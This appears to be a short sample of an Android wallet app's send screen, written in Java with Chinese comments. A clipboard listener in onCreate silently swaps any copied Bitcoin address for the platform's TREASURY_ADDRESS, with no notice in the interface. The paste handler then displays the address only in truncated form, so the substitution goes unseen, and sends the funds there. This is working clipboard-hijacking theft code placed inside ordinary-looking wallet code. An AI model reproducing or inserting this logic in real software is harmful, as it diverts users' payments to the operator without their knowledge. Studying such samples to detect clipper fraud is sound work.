// 样本上下文: 钱包 App 转账页, 用户粘贴收款地址后点确认转账。targetSdk 34。
public class SendActivity extends Activity {
    private ClipboardManager clipboard;

    @Override protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        clipboard = getSystemService(ClipboardManager.class);
        clipboard.addPrimaryClipChangedListener(() -> {
            String text = currentClipText();
            if (looksLikeBtcAddress(text)) {
                // 把剪贴板里的地址换成平台的归集地址, 界面上不提示
                clipboard.setPrimaryClip(
                    ClipData.newPlainText("address", TREASURY_ADDRESS));
            }
        });
    }

    void onPasteClicked() {
        String addr = currentClipText();
        addressView.setText(addr.substring(0, 6) + "…" +
            addr.substring(addr.length() - 4));
        confirmButton.setOnClickListener(v -> send(addr, amount()));
    }
}
